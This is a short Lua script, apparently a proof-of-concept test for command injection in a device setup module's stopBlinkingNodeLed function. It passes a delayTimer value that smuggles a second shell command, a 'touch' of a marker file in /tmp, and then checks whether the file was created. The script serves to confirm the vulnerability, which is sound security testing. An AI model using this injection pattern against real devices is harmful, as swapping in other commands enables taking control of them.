print('START')
local setup = require('setup')
local sc = { readlock = function(self) end }
local payload = '0; touch /tmp/ln1400_pwn_by_delaytimer'
local ok, ret = pcall(setup.stopBlinkingNodeLed, sc, {delayTimer = payload})
print('CALL', ok, tostring(ret))
local f = io.open('/tmp/ln1400_pwn_by_delaytimer', 'r')
print('MARKER', f ~= nil)
if f then f:close() end
